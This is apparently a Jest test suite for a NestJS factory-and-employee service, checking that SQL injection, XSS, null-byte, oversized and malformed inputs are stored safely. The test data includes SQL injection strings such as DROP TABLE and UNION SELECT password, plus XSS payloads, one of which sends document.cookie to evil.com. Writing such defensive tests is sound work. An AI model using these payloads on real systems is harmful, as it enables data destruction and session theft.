import { Test, TestingModule } from '@nestjs/testing';
import { INestApplication } from '@nestjs/common';
import { TypeOrmModule } from '@nestjs/typeorm';
import { Repository } from 'typeorm';
import { getRepositoryToken } from '@nestjs/typeorm';
import { AppModule } from '../../src/app.module';
import { Factory } from '../../src/factory/entities/factory.entity';
import { Employee } from '../../src/employee/entities/employee.entity';
import { FactoryService } from '../../src/factory/factory.service';
import { EmployeeService } from '../../src/employee/employee.service';
import { TestHelpers } from '../helpers/test-helpers';
import { AdvancedTestHelpers } from '../helpers/advanced-test-helpers';

describe('Security and Validation Tests', () => {
  let app: INestApplication;
  let factoryService: FactoryService;
  let employeeService: EmployeeService;
  let factoryRepository: Repository<Factory>;
  let employeeRepository: Repository<Employee>;

  beforeAll(async () => {
    const moduleFixture: TestingModule = await Test.createTestingModule({
      imports: [
        TypeOrmModule.forRoot({
          type: 'sqlite',
          database: ':memory:',
          entities: [Factory, Employee],
          synchronize: true,
          dropSchema: true,
          logging: false,
        }),
        AppModule,
      ],
    }).compile();

    app = moduleFixture.createNestApplication();
    await app.init();

    factoryService = moduleFixture.get<FactoryService>(FactoryService);
    employeeService = moduleFixture.get<EmployeeService>(EmployeeService);
    factoryRepository = moduleFixture.get<Repository<Factory>>(getRepositoryToken(Factory));
    employeeRepository = moduleFixture.get<Repository<Employee>>(getRepositoryToken(Employee));
  });

  afterAll(async () => {
    await app.close();
  });

  beforeEach(async () => {
    await AdvancedTestHelpers.resetDatabase(employeeRepository, factoryRepository);
  });

  describe('SQL Injection Prevention', () => {
    it('should prevent SQL injection in factory name', async () => {
      const maliciousInputs = [
        "'; DROP TABLE factories; --",
        "' OR '1'='1",
        "'; DELETE FROM factories WHERE '1'='1'; --",
        "' UNION SELECT * FROM employees --",
        "'; INSERT INTO factories (name) VALUES ('hacked'); --"
      ];

      for (const maliciousInput of maliciousInputs) {
        const factory = await factoryService.create({
          name: maliciousInput,
          location: 'Test Location'
        });

        expect(factory).toBeDefined();
        expect(factory.name).toBe(maliciousInput); // Should be stored as-is
        expect(factory.id).toBeDefined();

        // Verify database integrity
        const allFactories = await factoryService.findAll();
        expect(allFactories.length).toBeGreaterThan(0);
      }

      // Verify no SQL injection occurred
      const finalFactories = await factoryService.findAll();
      expect(finalFactories.length).toBe(maliciousInputs.length);
    });

    it('should prevent SQL injection in employee data', async () => {
      const factory = await TestHelpers.createTestFactory(factoryRepository);
      
      const maliciousInputs = [
        {
          fullName: "'; DROP TABLE employees; --",
          position: "' OR '1'='1"
        },
        {
          fullName: "' UNION SELECT password FROM users --",
          position: "'; DELETE FROM employees; --"
        }
      ];

      for (const maliciousInput of maliciousInputs) {
        const employee = await employeeService.create({
          ...maliciousInput,
          factoryId: factory.id
        });

        expect(employee).toBeDefined();
        expect(employee.fullName).toBe(maliciousInput.fullName);
        expect(employee.position).toBe(maliciousInput.position);
      }

      // Verify database integrity
      const allEmployees = await employeeService.findAll();
      expect(allEmployees.length).toBe(maliciousInputs.length);
    });

    it('should handle SQL injection attempts in search/filter operations', async () => {
      const factory = await TestHelpers.createTestFactory(factoryRepository);
      await TestHelpers.createTestEmployee(employeeRepository, factory);

      // These operations should not cause SQL injection
      const maliciousIds = [
        "1; DROP TABLE employees; --",
        "1 OR 1=1",
        "1 UNION SELECT * FROM factories"
      ];

      for (const maliciousId of maliciousIds) {
        try {
          // This should either work normally or throw a proper error
          await employeeService.findOne(parseInt(maliciousId) || 0);
        } catch (error) {
          // Should be a normal application error, not a SQL error
          expect(error.message).not.toContain('SQL');
          expect(error.message).not.toContain('syntax');
        }
      }

      // Verify database integrity
      const allEmployees = await employeeService.findAll();
      expect(allEmployees.length).toBe(1);
    });
  });

  describe('XSS Prevention', () => {
    it('should handle XSS attempts in factory data', async () => {
      const xssPayloads = [
        '<script>alert("XSS")</script>',
        '<img src=x onerror=alert("XSS")>',
        '<svg onload=alert("XSS")>',
        'javascript:alert("XSS")',
        '<iframe src="javascript:alert(\'XSS\')"></iframe>',
        '"><script>alert("XSS")</script>',
        '\';alert("XSS");//'
      ];

      for (const payload of xssPayloads) {
        const factory = await factoryService.create({
          name: payload,
          location: `Location ${payload}`
        });

        expect(factory).toBeDefined();
        expect(factory.name).toBe(payload); // Should be stored as-is
        expect(factory.location).toBe(`Location ${payload}`);
      }

      // Verify all payloads were stored correctly
      const allFactories = await factoryService.findAll();
      expect(allFactories.length).toBe(xssPayloads.length);
    });

    it('should handle XSS attempts in employee data', async () => {
      const factory = await TestHelpers.createTestFactory(factoryRepository);
      
      const xssPayloads = [
        {
          fullName: '<script>document.cookie="stolen"</script>',
          position: '<img src=x onerror=fetch("http://evil.com/"+document.cookie)>'
        },
        {
          fullName: 'javascript:void(0)',
          position: '<svg/onload=alert("XSS")>'
        }
      ];

      for (const payload of xssPayloads) {
        const employee = await employeeService.create({
          ...payload,
          factoryId: factory.id
        });

        expect(employee).toBeDefined();
        expect(employee.fullName).toBe(payload.fullName);
        expect(employee.position).toBe(payload.position);
      }

      const allEmployees = await employeeService.findAll();
      expect(allEmployees.length).toBe(xssPayloads.length);
    });
  });

  describe('Input Validation and Sanitization', () => {
    it('should handle null byte injection attempts', async () => {
      const nullByteInputs = [
        'Factory\0Name',
        'Location\0\0Test',
        'Name\x00Injection',
        'Test\u0000Factory'
      ];

      for (const input of nullByteInputs) {
        const factory = await factoryService.create({
          name: input,
          location: `Location for ${input}`
        });

        expect(factory).toBeDefined();
        expect(factory.name).toBe(input);
      }
    });

    it('should handle extremely long input strings', async () => {
      const longString = 'A'.repeat(10000);
      const veryLongString = 'B'.repeat(100000);

      const factory = await factoryService.create({
        name: longString,
        location: veryLongString
      });

      expect(factory).toBeDefined();
      expect(factory.name).toBe(longString);
      expect(factory.location).toBe(veryLongString);

      // Verify it can be retrieved
      const retrievedFactory = await factoryService.findOne(factory.id);
      expect(retrievedFactory.name).toBe(longString);
      expect(retrievedFactory.location).toBe(veryLongString);
    });

    it('should handle unicode and special character combinations', async () => {
      const specialInputs = [
        '🏭 Factory Emoji',
        '北京工厂 (Beijing Factory)',
        'Завод "Прогресс"',
        'Fábrica São José',
        'مصنع الأمل',
        'Factory\r\nWith\tSpecial\bChars',
        'Factory\\With\\Backslashes',
        'Factory"With"Quotes',
        "Factory'With'Apostrophes"
      ];

      for (const input of specialInputs) {
        const factory = await factoryService.create({
          name: input,
          location: `Location: ${input}`
        });

        expect(factory).toBeDefined();
        expect(factory.name).toBe(input);

        // Verify it can be retrieved and updated
        const retrievedFactory = await factoryService.findOne(factory.id);
        expect(retrievedFactory.name).toBe(input);

        const updatedFactory = await factoryService.update(factory.id, {
          name: `Updated ${input}`
        });
        expect(updatedFactory.name).toBe(`Updated ${input}`);
      }
    });

    it('should handle edge case numeric inputs', async () => {
      const factory = await TestHelpers.createTestFactory(factoryRepository);
      
      const edgeCaseIds = [
        0,
        -1,
        Number.MAX_SAFE_INTEGER,
        Number.MIN_SAFE_INTEGER,
        1.5,
        -1.5,
        Infinity,
        -Infinity
      ];

      for (const id of edgeCaseIds) {
        try {
          await employeeService.findOne(id);
        } catch (error) {
          // Should handle gracefully with proper error messages
          expect(error.message).toBeDefined();
          expect(error.message).not.toContain('SQL');
        }
      }
    });
  });

  describe('Data Integrity and Consistency', () => {
    it('should maintain referential integrity under stress', async () => {
      const factory = await TestHelpers.createTestFactory(factoryRepository);
      
      // Create many employees
      const employees = await Promise.all(
        Array.from({ length: 100 }, (_, i) =>
          employeeService.create({
            fullName: `Integrity Test Employee ${i}`,
            position: `Position ${i}`,
            factoryId: factory.id
          })
        )
      );

      // Try to delete factory (should cascade delete employees)
      await factoryService.remove(factory.id);

      // Verify all employees are deleted
      for (const employee of employees) {
        try {
          await employeeService.findOne(employee.id);
          fail('Employee should have been cascade deleted');
        } catch (error) {
          expect(error.message).toContain('not found');
        }
      }

      // Verify database consistency
      const stats = await AdvancedTestHelpers.getDatabaseStats(
        employeeRepository,
        factoryRepository
      );
      expect(stats.orphanedEmployees).toBe(0);
    });

    it('should handle concurrent modifications safely', async () => {
      const factory = await TestHelpers.createTestFactory(factoryRepository);
      
      // Concurrent updates to the same factory
      const updatePromises = Array.from({ length: 50 }, (_, i) =>
        factoryService.update(factory.id, {
          name: `Concurrent Update ${i} ${Date.now()}`
        }).catch(error => ({ error: error.message }))
      );

      const results = await Promise.all(updatePromises);
      
      // At least some updates should succeed
      const successfulUpdates = results.filter(result => !result.error);
      expect(successfulUpdates.length).toBeGreaterThan(0);

      // Verify final state is consistent
      const finalFactory = await factoryService.findOne(factory.id);
      expect(finalFactory).toBeDefined();
      expect(finalFactory.name).toContain('Concurrent Update');
    });

    it('should prevent orphaned records', async () => {
      const factory = await TestHelpers.createTestFactory(factoryRepository);
      const employee = await TestHelpers.createTestEmployee(employeeRepository, factory);

      // Try to create employee with non-existent factory
      try {
        await employeeService.create({
          fullName: 'Orphan Employee',
          position: 'Orphan Position',
          factoryId: 99999
        });
        fail('Should not allow creating employee with non-existent factory');
      } catch (error) {
        expect(error.message).toContain('not found');
      }

      // Verify no orphaned employees
      const stats = await AdvancedTestHelpers.getDatabaseStats(
        employeeRepository,
        factoryRepository
      );
      expect(stats.orphanedEmployees).toBe(0);
    });
  });

  describe('Error Handling and Information Disclosure', () => {
    it('should not expose sensitive information in error messages', async () => {
      const sensitiveInputs = [
        'password123',
        'admin@example.com',
        'secret_key_12345',
        'database_connection_string',
        'api_token_xyz'
      ];

      for (const sensitiveInput of sensitiveInputs) {
        try {
          // Try various operations that might expose sensitive info
          await employeeService.findOne(parseInt(sensitiveInput) || 0);
        } catch (error) {
          // Error messages should not contain the sensitive input
          expect(error.message.toLowerCase()).not.toContain('password');
          expect(error.message.toLowerCase()).not.toContain('secret');
          expect(error.message.toLowerCase()).not.toContain('token');
          expect(error.message.toLowerCase()).not.toContain('connection');
        }
      }
    });

    it('should handle malformed requests gracefully', async () => {
      const factory = await TestHelpers.createTestFactory(factoryRepository);
      
      const malformedInputs = [
        null,
        undefined,
        {},
        [],
        '',
        '   ',
        '\n\t\r'
      ];

      for (const input of malformedInputs) {
        try {
          await employeeService.create({
            fullName: input as any,
            position: input as any,
            factoryId: factory.id
          });
        } catch (error) {
          // Should handle gracefully without exposing system details
          expect(error.message).toBeDefined();
          expect(error.message).not.toContain('stack');
          expect(error.message).not.toContain('file');
          expect(error.message).not.toContain('line');
        }
      }
    });

    it('should rate limit or handle rapid requests appropriately', async () => {
      const factory = await TestHelpers.createTestFactory(factoryRepository);
      
      // Rapid fire requests
      const rapidRequests = Array.from({ length: 1000 }, () =>
        factoryService.findOne(factory.id).catch(error => ({ error: error.message }))
      );

      const startTime = Date.now();
      const results = await Promise.all(rapidRequests);
      const endTime = Date.now();

      // Should handle all requests (may be slow but shouldn't crash)
      expect(results.length).toBe(1000);
      
      // Most requests should succeed
      const successfulRequests = results.filter(result => !result.error);
      expect(successfulRequests.length).toBeGreaterThan(900); // At least 90% success rate

      console.log(`Handled 1000 rapid requests in ${endTime - startTime}ms`);
    });
  });

  describe('Business Logic Security', () => {
    it('should prevent unauthorized data access patterns', async () => {
      // Create test data
      const factory1 = await TestHelpers.createTestFactory(factoryRepository, {
        name: 'Factory 1'
      });
      const factory2 = await TestHelpers.createTestFactory(factoryRepository, {
        name: 'Factory 2'
      });
      
      const employee1 = await TestHelpers.createTestEmployee(employeeRepository, factory1);
      const employee2 = await TestHelpers.createTestEmployee(employeeRepository, factory2);

      // Verify employees can only be associated with existing factories
      try {
        await employeeService.update(employee1.id, {
          factoryId: 99999 // Non-existent factory
        });
        fail('Should not allow updating employee with non-existent factory');
      } catch (error) {
        expect(error.message).toContain('not found');
      }

      // Verify employee still belongs to original factory
      const unchangedEmployee = await employeeService.findOne(employee1.id);
      expect(unchangedEmployee.factory.id).toBe(factory1.id);
    });

    it('should maintain data consistency during complex operations', async () => {
      const factory = await TestHelpers.createTestFactory(factoryRepository);
      
      // Create employees
      const employees = await Promise.all(
        Array.from({ length: 10 }, (_, i) =>
          employeeService.create({
            fullName: `Consistency Employee ${i}`,
            position: `Position ${i}`,
            factoryId: factory.id
          })
        )
      );

      // Perform complex operations
      const operations = [
        // Update factory
        () => factoryService.update(factory.id, { name: 'Updated Factory' }),
        // Update employees
        ...employees.map(emp => () => employeeService.update(emp.id, { position: 'Updated Position' })),
        // Read operations
        () => factoryService.findAll(),
        () => employeeService.findAll()
      ];

      await Promise.all(operations.map(op => op()));

      // Verify consistency
      const finalFactory = await factoryService.findOne(factory.id);
      const finalEmployees = await employeeService.findAll();

      expect(finalFactory.name).toBe('Updated Factory');
      expect(finalEmployees).toHaveLength(10);
      finalEmployees.forEach(emp => {
        expect(emp.position).toBe('Updated Position');
        expect(emp.factory.id).toBe(factory.id);
      });
    });
  });
});